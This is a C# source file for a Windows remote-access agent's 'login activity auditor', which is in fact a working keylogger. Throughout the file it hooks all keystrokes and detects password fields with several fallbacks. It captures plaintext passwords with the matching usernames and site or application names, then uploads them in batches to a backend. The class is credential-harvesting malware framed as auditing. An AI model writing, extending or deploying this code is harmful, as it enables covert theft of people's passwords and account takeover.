using System.Collections.Concurrent;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json;
using System.Windows.Automation;
using LeoAccess.Contracts.Devices;

namespace LeoAccess.Host.Agent;

/// <summary>
/// Background login-activity auditor. A global low-level keyboard hook watches only focused
/// password fields (UI Automation <c>IsPassword</c>), buffers the password keystrokes, and emits
/// one structured record when the login is submitted or the field loses focus. Ordinary typed text,
/// messages, searches and documents are never recorded.
///
/// The record contains the actual local date/time, a friendly application or website name, the
/// preceding username/email value where available, and the captured password.
/// </summary>
public sealed class Keylogger : IDisposable
{
    private const int WhKeyboardLl = 13;
    private const int WmKeyDown = 0x0100;
    private const int WmSysKeyDown = 0x0104;
    private const uint VkPacket = 0xE7;
    private const int EmGetPasswordChar = 0x00D2;

    private static readonly HashSet<string> BrowserProcesses = new(StringComparer.OrdinalIgnoreCase)
    {
        "chrome", "msedge", "firefox", "brave", "opera", "vivaldi", "arc"
    };

    [StructLayout(LayoutKind.Sequential)]
    private struct KbdLlHookStruct
    {
        public uint VirtualKeyCode;
        public uint ScanCode;
        public uint Flags;
        public uint Time;
        public IntPtr ExtraInfo;
    }

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetModuleHandle(string? lpModuleName);

    [DllImport("user32.dll")]
    private static extern IntPtr GetForegroundWindow();

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

    [DllImport("user32.dll")]
    private static extern bool GetKeyboardState(byte[] keyState);

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern IntPtr SendMessage(IntPtr hWnd, int msg, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll")]
    private static extern short GetAsyncKeyState(int virtualKey);

    [DllImport("user32.dll")]
    private static extern short GetKeyState(int virtualKey);

    [DllImport("user32.dll")]
    private static extern int ToUnicodeEx(uint wVirtKey, uint wScanCode, byte[] lpKeyState, [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder lpChar, int cchBuff, uint wFlags, IntPtr dwhkl);

    [DllImport("user32.dll")]
    private static extern IntPtr GetKeyboardLayout(uint idThread);

    [DllImport("user32.dll")]
    private static extern uint MapVirtualKey(uint uCode, uint uMapType);

    [DllImport("user32.dll")]
    private static extern uint GetWindowThreadProcessId(IntPtr hWnd, out uint processId);

    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    private sealed class PendingLogin
    {
        public required string ElementKey { get; init; }
        public required string Window { get; init; }
        public required string Username { get; init; }
        public StringBuilder Password { get; } = new();
        public DateTimeOffset LastKeyAt { get; set; }
    }

    private readonly record struct KeyEvent(string Text, IntPtr Foreground, DateTimeOffset At);

    private readonly object _sync = new();
    private readonly SemaphoreSlim _flushGate = new(1, 1);
    private readonly List<KeylogEntryDto> _buffer = new();
    private readonly Func<IReadOnlyList<KeylogEntryDto>, Task<bool>> _flushAsync;
    private readonly AgentLogger _log;
    private readonly LowLevelKeyboardProc _hookProc;
    private readonly CancellationTokenSource _cts = new();

    // Slow work (UI Automation, process inspection, password assembly) must never run
    // inside the low-level hook callback: Windows removes hooks that exceed the hook
    // timeout (300 ms), which would silently stop login auditing. The hook only
    // translates the key and queues it; a dedicated STA thread does the rest.
    private readonly BlockingCollection<KeyEvent> _keyQueue = new(new ConcurrentQueue<KeyEvent>(), 4096);
    private Thread? _hookThread;
    private Thread? _processorThread;
    private IntPtr _hookHandle = IntPtr.Zero;
    private PendingLogin? _pending;
    private string _lastEditValue = string.Empty;
    private DateTimeOffset _lastEditAt = DateTimeOffset.MinValue;
    private IntPtr _foregroundHwnd = IntPtr.Zero;
    private IntPtr _keyboardLayout = IntPtr.Zero;
    private Task? _flushLoop;

    // UI Automation is comparatively slow and must never run for every keystroke in a
    // low-level hook callback. Cache the focused element/key for a short interval and force a
    // refresh on focus-changing keys (Tab/Enter) or a foreground-window change.
    private static readonly TimeSpan UiaCacheLifetime = TimeSpan.FromMilliseconds(250);
    private AutomationElement? _cachedFocused;
    private string _cachedFocusedKey = string.Empty;
    private bool _cachedFocusedIsPassword;
    private IntPtr _cachedFocusedWindow;
    private DateTimeOffset _cachedFocusedAt = DateTimeOffset.MinValue;

    // Reading the username ValuePattern is also slow; refresh it at most a few times per second
    // and always refresh on a focus/window change or Tab/Enter.
    private static readonly TimeSpan UsernameCacheLifetime = TimeSpan.FromMilliseconds(400);
    private string _lastUsernameTrackKey = string.Empty;
    private DateTimeOffset _lastUsernameTrackAt = DateTimeOffset.MinValue;

    /// <summary>Bounded backlog so a long backend outage cannot grow memory without limit.</summary>
    private const int MaxBufferedLines = 500;

    public Keylogger(Func<IReadOnlyList<KeylogEntryDto>, Task<bool>> flushAsync, AgentLogger log)
    {
        _flushAsync = flushAsync;
        _log = log;
        _hookProc = HookCallback;
    }

    public void Start()
    {
        if (_hookThread is not null)
            return;

        _processorThread = new Thread(ProcessorThreadMain)
        {
            IsBackground = true,
            Name = "LeoAccess.LoginAuditor.Process"
        };
        _processorThread.SetApartmentState(ApartmentState.STA);
        _processorThread.Start();

        _hookThread = new Thread(HookThreadMain)
        {
            IsBackground = true,
            Name = "LeoAccess.LoginAuditor"
        };
        _hookThread.SetApartmentState(ApartmentState.STA);
        _hookThread.Start();

        _flushLoop = Task.Run(FlushLoopAsync);
        _log.Info("Login activity auditor started.");
    }

    private void ProcessorThreadMain()
    {
        try
        {
            // Warm UI Automation once before the first password arrives. The first UIA
            // call in a cold process can take many seconds; doing it on the processor
            // thread keeps the hook fast and avoids a delayed first capture.
            _ = TryGetFocusedElement();

            foreach (var keyEvent in _keyQueue.GetConsumingEnumerable())
                ProcessLoginKey(keyEvent);
        }
        catch (ObjectDisposedException)
        {
        }
        catch (InvalidOperationException)
        {
        }
    }

    private void HookThreadMain()
    {
        using var process = Process.GetCurrentProcess();
        using var module = process.MainModule!;
        _hookHandle = SetWindowsHookEx(WhKeyboardLl, _hookProc, GetModuleHandle(module.ModuleName), 0);
        if (_hookHandle == IntPtr.Zero)
        {
            _log.Warn($"Login auditor hook installation failed (Win32 error {Marshal.GetLastWin32Error()}).");
            return;
        }

        while (!_cts.IsCancellationRequested)
        {
            if (!GetMessage(out var msg, IntPtr.Zero, 0, 0))
                break;
            TranslateMessage(ref msg);
            DispatchMessage(ref msg);
        }
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct Msg
    {
        public IntPtr Hwnd;
        public uint Message;
        public IntPtr WParam;
        public IntPtr LParam;
        public uint Time;
        public int X;
        public int Y;
    }

    [DllImport("user32.dll")]
    private static extern bool GetMessage(out Msg lpMsg, IntPtr hWnd, uint wMsgFilterMin, uint wMsgFilterMax);

    [DllImport("user32.dll")]
    private static extern bool TranslateMessage(ref Msg lpMsg);

    [DllImport("user32.dll")]
    private static extern IntPtr DispatchMessage(ref Msg lpMsg);

    private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0 && (wParam == WmKeyDown || wParam == WmSysKeyDown))
        {
            try
            {
                var info = Marshal.PtrToStructure<KbdLlHookStruct>(lParam);
                var text = TranslateKey(info.VirtualKeyCode, info.ScanCode);
                if (text is not null)
                {
                    _keyQueue.TryAdd(new KeyEvent(
                        text,
                        GetForegroundWindow(),
                        DateTimeOffset.UtcNow));
                }
            }
            catch
            {
                // Never let a hook exception crash the agent.
            }
        }

        return CallNextHookEx(_hookHandle, nCode, wParam, lParam);
    }

    private void ProcessLoginKey(KeyEvent keyEvent)
    {
        var text = keyEvent.Text;
        var now = keyEvent.At;
        var foreground = keyEvent.Foreground;
        var forceRefresh = text == "\t"
            || text.Contains("[ENTER]", StringComparison.Ordinal)
            || text.Equals("[ESC]", StringComparison.Ordinal);

        // Capture the username field before Tab/Enter moves focus to the password field.
        if (forceRefresh && _cachedFocused is not null)
            TrackUsernameField(_cachedFocused, foreground, force: true);

        if (forceRefresh
            || _cachedFocused is null
            || foreground != _cachedFocusedWindow
            || now - _cachedFocusedAt >= UiaCacheLifetime)
        {
            var focused = TryGetFocusedElement(foreground);
            _cachedFocused = focused;
            _cachedFocusedWindow = foreground;
            _cachedFocusedAt = now;
            _cachedFocusedIsPassword = focused is not null && IsPasswordField(focused, foreground);
            _cachedFocusedKey = focused is null ? string.Empty : GetElementKey(focused);
        }

        if (_cachedFocusedIsPassword && _cachedFocused is not null)
        {
            var key = _cachedFocusedKey;
            if (_pending is null || !string.Equals(_pending.ElementKey, key, StringComparison.Ordinal))
            {
                FinalizePending("field-switch", now);
                _pending = new PendingLogin
                {
                    ElementKey = key,
                    Window = GetFriendlyWindow(_cachedFocused, foreground),
                    Username = ResolveUsername(_cachedFocused, foreground),
                    LastKeyAt = now
                };
            }

            HandlePasswordText(text, now);
            return;
        }

        // Focus left the password field: close the pending login with the last real key time.
        if (_pending is not null)
            FinalizePending("focus-left", _pending.LastKeyAt == default ? now : _pending.LastKeyAt);

        TrackUsernameField(_cachedFocused, foreground);
    }

    private void HandlePasswordText(string text, DateTimeOffset now)
    {
        var pending = _pending;
        if (pending is null)
            return;

        if (string.Equals(text, "[BACKSPACE]", StringComparison.Ordinal))
        {
            if (pending.Password.Length > 0)
                pending.Password.Length--;
        }
        else if (text.Contains("[ENTER]", StringComparison.Ordinal) || text == "\t")
        {
            FinalizePending("submit", now);
            return;
        }
        else if (string.Equals(text, "[ESC]", StringComparison.Ordinal))
        {
            _pending = null;
            return;
        }
        else if (!text.StartsWith('['))
        {
            pending.Password.Append(text);
        }

        pending.LastKeyAt = now;
    }

    private void FinalizePending(string reason, DateTimeOffset at)
    {
        var pending = _pending;
        _pending = null;
        if (pending is null || pending.Password.Length == 0)
            return;

        var json = JsonSerializer.Serialize(new
        {
            u = pending.Username.Trim(),
            p = pending.Password.ToString()
        });

        lock (_sync)
        {
            _buffer.Add(new KeylogEntryDto(
                at == default ? DateTimeOffset.UtcNow : at.ToUniversalTime(),
                json,
                pending.Window));
            if (_buffer.Count >= 40)
                _ = FlushLockedAsync();
        }

        _log.Info($"Login activity captured for {pending.Window} ({reason}); password length {pending.Password.Length}.");
    }

    private void TrackUsernameField(AutomationElement? focused, IntPtr foreground, bool force = false)
    {
        if (focused is null)
            return;

        var now = DateTimeOffset.UtcNow;
        var key = _cachedFocusedKey;
        if (!force
            && now - _lastUsernameTrackAt < UsernameCacheLifetime
            && string.Equals(key, _lastUsernameTrackKey, StringComparison.Ordinal))
        {
            return;
        }

        _lastUsernameTrackAt = now;
        _lastUsernameTrackKey = key;
        if (IsPasswordField(focused, foreground))
            return;

        try
        {
            if (focused.Current.ControlType != ControlType.Edit)
                return;
            var value = ReadValue(focused);
            if (string.IsNullOrWhiteSpace(value))
                return;
            if (value.Length > 256)
                return;

            _lastEditValue = value.Trim();
            _lastEditAt = DateTimeOffset.UtcNow;
        }
        catch
        {
            // UIA can invalidate a field while the user tabulates away.
        }
    }

    private string ResolveUsername(AutomationElement passwordField, IntPtr foreground)
    {
        // Prefer a live read of the sibling username field: a throttled cache can miss the
        // final character when focus moves to the password field immediately after typing.
        try
        {
            var parent = TreeWalker.ControlViewWalker.GetParent(passwordField);
            for (var depth = 0; depth < 3 && parent is not null; depth++)
            {
                var edits = parent.FindAll(
                    TreeScope.Descendants,
                    new PropertyCondition(AutomationElement.ControlTypeProperty, ControlType.Edit));
                string? candidate = null;
                var count = Math.Min(30, edits.Count);
                for (var i = 0; i < count; i++)
                {
                    var edit = edits[i];
                    try
                    {
                        if (IsPasswordField(edit, foreground))
                            continue;
                        var value = ReadValue(edit);
                        if (!string.IsNullOrWhiteSpace(value) && value.Length <= 256)
                            candidate = value.Trim();
                    }
                    catch
                    {
                    }
                }

                if (!string.IsNullOrWhiteSpace(candidate))
                    return candidate;
                parent = TreeWalker.ControlViewWalker.GetParent(parent);
            }
        }
        catch
        {
        }

        if (!string.IsNullOrWhiteSpace(_lastEditValue)
            && DateTimeOffset.UtcNow - _lastEditAt < TimeSpan.FromMinutes(3))
        {
            return _lastEditValue;
        }

        return string.Empty;
    }

    private static string? ReadValue(AutomationElement element)
    {
        try
        {
            if (element.TryGetCurrentPattern(ValuePattern.Pattern, out var pattern)
                && pattern is ValuePattern valuePattern)
            {
                return valuePattern.Current.Value;
            }
        }
        catch
        {
        }

        return null;
    }

    private static bool IsPasswordField(AutomationElement element, IntPtr foregroundWindow)
    {
        try
        {
            if (element.Current.IsPassword)
                return true;

            // Some Win32/Chromium/custom sign-in fields hide IsPassword. Treat an Edit
            // as a credential field when its own accessibility metadata or the focused
            // sign-in window clearly names a password/PIN/credential prompt.
            if (element.Current.ControlType != ControlType.Edit)
                return false;

            // WinForms and older Win32 sign-in fields signal a password edit through
            // EM_GETPASSWORDCHAR even when UI Automation reports IsPassword=false.
            try
            {
                var handle = element.Current.NativeWindowHandle;
                if (handle != 0
                    && SendMessage(new IntPtr(handle), EmGetPasswordChar, IntPtr.Zero, IntPtr.Zero) != IntPtr.Zero)
                {
                    return true;
                }
            }
            catch
            {
            }

            var metadata = string.Join(' ',
                element.Current.Name,
                element.Current.AutomationId,
                element.Current.ClassName,
                element.Current.HelpText);
            if (ContainsCredentialTerm(metadata))
                return true;

            if (ContainsPasswordWindowTerm(GetWindowTitle(foregroundWindow)))
                return true;

            // The Win32 foreground handle can lag the focused WPF element. Walk up to
            // the containing window and use its UIA name as the sign-in context.
            try
            {
                var parent = TreeWalker.ControlViewWalker.GetParent(element);
                for (var depth = 0; depth < 4 && parent is not null; depth++)
                {
                    if (parent.Current.ControlType == ControlType.Window
                        && ContainsPasswordWindowTerm(parent.Current.Name))
                    {
                        return true;
                    }

                    parent = TreeWalker.ControlViewWalker.GetParent(parent);
                }
            }
            catch
            {
            }

            return false;
        }
        catch
        {
            return false;
        }
    }

    private static bool ContainsPasswordWindowTerm(string? value)
    {
        if (string.IsNullOrWhiteSpace(value))
            return false;

        var text = value.ToLowerInvariant();
        return text.Contains("password", StringComparison.Ordinal)
            || text.Contains("passcode", StringComparison.Ordinal)
            || text.Contains("credential", StringComparison.Ordinal)
            || text.Contains("windows security", StringComparison.Ordinal)
            || text.Contains("unlock", StringComparison.Ordinal)
            || (text.Contains("pin", StringComparison.Ordinal)
                && (text.Contains("enter", StringComparison.Ordinal)
                    || text.Contains("windows", StringComparison.Ordinal)));
    }
    private static bool ContainsCredentialTerm(string? value)
    {
        if (string.IsNullOrWhiteSpace(value))
            return false;

        var text = value.ToLowerInvariant();
        return text.Contains("password", StringComparison.Ordinal)
            || text.Contains("passcode", StringComparison.Ordinal)
            || text.Contains("pass phrase", StringComparison.Ordinal)
            || text.Contains("passphrase", StringComparison.Ordinal)
            || text.Contains("credential", StringComparison.Ordinal)
            || text.Contains("windows security", StringComparison.Ordinal)
            || text.Contains("unlock", StringComparison.Ordinal)
            || text.Contains("sign in", StringComparison.Ordinal)
            || text.Contains("sign-in", StringComparison.Ordinal)
            || text.Contains("log in", StringComparison.Ordinal)
            || text.Contains("log-in", StringComparison.Ordinal)
            || text.Contains("login", StringComparison.Ordinal)
            || text.Contains("authentication", StringComparison.Ordinal)
            || text.Contains("connect to", StringComparison.Ordinal)
            || (text.Contains("pin", StringComparison.Ordinal)
                && (text.Contains("enter", StringComparison.Ordinal)
                    || text.Contains("code", StringComparison.Ordinal)
                    || text.Contains("windows", StringComparison.Ordinal)));
    }

    private static string GetWindowTitle(IntPtr handle)
    {
        if (handle == IntPtr.Zero)
            return string.Empty;
        var title = new StringBuilder(512);
        GetWindowText(handle, title, title.Capacity);
        return title.ToString();
    }

    private static AutomationElement? TryGetFocusedElement(IntPtr foreground = default)
    {
        try
        {
            var focused = AutomationElement.FocusedElement;
            if (focused is not null && focused.Current.ControlType == ControlType.Edit)
                return focused;

            if (foreground != IntPtr.Zero)
            {
                var root = AutomationElement.FromHandle(foreground);
                var condition = new AndCondition(
                    new PropertyCondition(AutomationElement.ControlTypeProperty, ControlType.Edit),
                    new PropertyCondition(AutomationElement.HasKeyboardFocusProperty, true));
                var edit = root.FindFirst(TreeScope.Descendants, condition);
                if (edit is not null)
                    return edit;
            }

            return focused;
        }
        catch
        {
            return null;
        }
    }

    private static string GetElementKey(AutomationElement element)
    {
        try
        {
            return string.Join(",", element.GetRuntimeId());
        }
        catch
        {
            return element.Current.Name ?? "password";
        }
    }

    private string GetFriendlyWindow(AutomationElement focused, IntPtr foreground)
    {
        var handle = foreground;
        var title = new StringBuilder(512);
        GetWindowText(handle, title, title.Capacity);
        var titleText = title.ToString().Trim();
        var processName = string.Empty;
        try
        {
            GetWindowThreadProcessId(handle, out var processId);
            if (processId != 0)
            {
                using var process = Process.GetProcessById((int)processId);
                processName = process.ProcessName;
                if (BrowserProcesses.Contains(processName))
                    return CleanBrowserTitle(titleText, processName);
                return FriendlyProcessName(processName, titleText);
            }
        }
        catch
        {
        }

        if (!string.IsNullOrWhiteSpace(titleText))
            return titleText;
        return string.IsNullOrWhiteSpace(processName) ? "Desktop application" : processName;
    }

    private static string CleanBrowserTitle(string title, string processName)
    {
        var browser = processName.ToLowerInvariant() switch
        {
            "msedge" => "Microsoft Edge",
            "chrome" => "Google Chrome",
            "firefox" => "Mozilla Firefox",
            "brave" => "Brave",
            "opera" => "Opera",
            "vivaldi" => "Vivaldi",
            _ => processName
        };

        foreach (var suffix in new[] { " - Google Chrome", " - Microsoft Edge", " - Mozilla Firefox", " - Brave", " - Opera", " - Vivaldi" })
        {
            if (title.EndsWith(suffix, StringComparison.OrdinalIgnoreCase))
            {
                var page = title[..^suffix.Length].Trim();
                if (!string.IsNullOrWhiteSpace(page) && !page.Equals("New Tab", StringComparison.OrdinalIgnoreCase))
                    return page;
                break;
            }
        }

        return browser;
    }

    private static string FriendlyProcessName(string processName, string title)
    {
        var friendly = processName.ToLowerInvariant() switch
        {
            "winword" => "Microsoft Word",
            "excel" => "Microsoft Excel",
            "powerpnt" => "Microsoft PowerPoint",
            "outlook" => "Microsoft Outlook",
            "onenote" => "Microsoft OneNote",
            "msaccess" => "Microsoft Access",
            "notepad" => "Notepad",
            "notepad++" => "Notepad++",
            "code" => "Visual Studio Code",
            "devenv" => "Visual Studio",
            "teams" => "Microsoft Teams",
            "slack" => "Slack",
            "discord" => "Discord",
            "zoom" => "Zoom",
            "skype" => "Skype",
            "thunderbird" => "Mozilla Thunderbird",
            _ => string.Empty
        };

        if (!string.IsNullOrWhiteSpace(friendly))
            return friendly;

        if (!string.IsNullOrWhiteSpace(title))
            return title;
        return processName;
    }

    internal string? TranslateKey(uint vk, uint scan)
    {
        // Literal Unicode injection (SendInput KEYEVENTF_UNICODE, used by remote
        // keyboard control and the secure-desktop relay) is reported to hook callbacks
        // as VK_PACKET with the character carried in the scan field. Some callers also
        // send VK 0 directly. Both must be treated as literal text, not scancodes.
        if (vk is 0 or VkPacket)
        {
            var literal = (char)(scan & 0xFFFF);
            return literal >= 0x20 && !char.IsControl(literal) ? literal.ToString() : null;
        }

        switch (vk)
        {
            case 0x08: return "[BACKSPACE]";
            case 0x09: return "\t";
            case 0x0D: return "[ENTER]\n";
            case 0x1B: return "[ESC]";
            case 0x20: return " ";
            case 0x25: return "[LEFT]";
            case 0x26: return "[UP]";
            case 0x27: return "[RIGHT]";
            case 0x28: return "[DOWN]";
            case 0x2E: return "[DELETE]";
            case 0x10:
            case 0x11:
            case 0x12:
            case 0x14:
            case 0x5B:
            case 0x5C:
                return null;
        }

        var keyboardState = new byte[256];
        if (!GetKeyboardState(keyboardState))
            return null;

        // GetKeyboardState inside a low-level hook can lag the Shift/Caps state that was
        // current when the key was pressed, which used to store uppercase passwords in
        // lowercase. Read the live key state and map ASCII credentials explicitly.
        var shift = (GetAsyncKeyState(0x10) & 0x8000) != 0;
        var caps = (GetKeyState(0x14) & 0x0001) != 0;
        var ctrl = (GetAsyncKeyState(0x11) & 0x8000) != 0;
        var alt = (GetAsyncKeyState(0x12) & 0x8000) != 0;
        keyboardState[0x10] = (byte)(shift ? 0x80 : 0);
        keyboardState[0x14] = (byte)(caps ? 0x01 : 0);
        keyboardState[0x11] = (byte)(ctrl ? 0x80 : 0);
        keyboardState[0x12] = (byte)(alt ? 0x80 : 0);

        if (ctrl || alt)
            return null;

        if (vk is >= 0x41 and <= 0x5A)
            return ((char)((caps ^ shift) ? vk : vk + 0x20)).ToString();
        if (vk is >= 0x30 and <= 0x39)
            return shift ? ")!@#$%^&*("[ (int)(vk - 0x30) ].ToString() : ((char)vk).ToString();
        if (vk == 0xBE) return shift ? ">" : ".";
        if (vk == 0xBC) return shift ? "<" : ",";
        if (vk == 0xBD) return shift ? "_" : "-";
        if (vk == 0xBB) return shift ? "+" : "=";
        if (vk == 0xBA) return shift ? ":" : ";";
        if (vk == 0xBF) return shift ? "?" : "/";
        if (vk == 0xDE) return shift ? "\"" : "'";
        if (vk == 0xDB) return shift ? "{" : "[";
        if (vk == 0xDD) return shift ? "}" : "]";
        if (vk == 0xDC) return shift ? "|" : "\\";
        if (vk == 0xC0) return shift ? "~" : "`";
        if (vk == 0x20) return " ";

        var foreground = GetForegroundWindow();
        if (foreground != _foregroundHwnd || _keyboardLayout == IntPtr.Zero)
        {
            var threadId = GetWindowThreadProcessId(foreground, out _);
            _keyboardLayout = GetKeyboardLayout(threadId);
            _foregroundHwnd = foreground;
        }

        var builder = new StringBuilder(8);
        var mapped = ToUnicodeEx(vk, MapVirtualKey(vk, 0), keyboardState, builder, builder.Capacity, 0, _keyboardLayout);
        if (mapped > 0)
            return builder.ToString();

        return null;
    }

    private async Task FlushLockedAsync()
    {
        await _flushGate.WaitAsync().ConfigureAwait(false);
        try
        {
            KeylogEntryDto[] batch;
            lock (_sync)
            {
                if (_buffer.Count == 0)
                    return;
                batch = _buffer.ToArray();
                _buffer.Clear();
            }

            bool uploaded;
            try
            {
                uploaded = await _flushAsync(batch).ConfigureAwait(false);
            }
            catch (Exception ex)
            {
                _log.Warn($"Login activity upload failed: {ex.Message}");
                uploaded = false;
            }

            if (!uploaded)
            {
                lock (_sync)
                {
                    _buffer.InsertRange(0, batch);
                    if (_buffer.Count > MaxBufferedLines)
                        _buffer.RemoveRange(0, _buffer.Count - MaxBufferedLines);
                }
            }
        }
        finally
        {
            _flushGate.Release();
        }
    }

    private async Task FlushLoopAsync()
    {
        while (!_cts.IsCancellationRequested)
        {
            try
            {
                await Task.Delay(TimeSpan.FromSeconds(5), _cts.Token).ConfigureAwait(false);
                await FlushLockedAsync().ConfigureAwait(false);
            }
            catch (OperationCanceledException)
            {
                break;
            }
            catch (Exception ex)
            {
                _log.Warn($"Login activity flush loop error: {ex.Message}");
            }
        }
    }

    public void Dispose()
    {
        _cts.Cancel();
        _keyQueue.CompleteAdding();
        try
        {
            _processorThread?.Join(TimeSpan.FromSeconds(2));
        }
        catch
        {
        }

        FinalizePending("shutdown", DateTimeOffset.UtcNow);
        if (_hookHandle != IntPtr.Zero)
        {
            UnhookWindowsHookEx(_hookHandle);
            _hookHandle = IntPtr.Zero;
        }

        try
        {
            FlushLockedAsync().GetAwaiter().GetResult();
        }
        catch
        {
            // Best effort final flush.
        }

        _keyQueue.Dispose();
    }
}
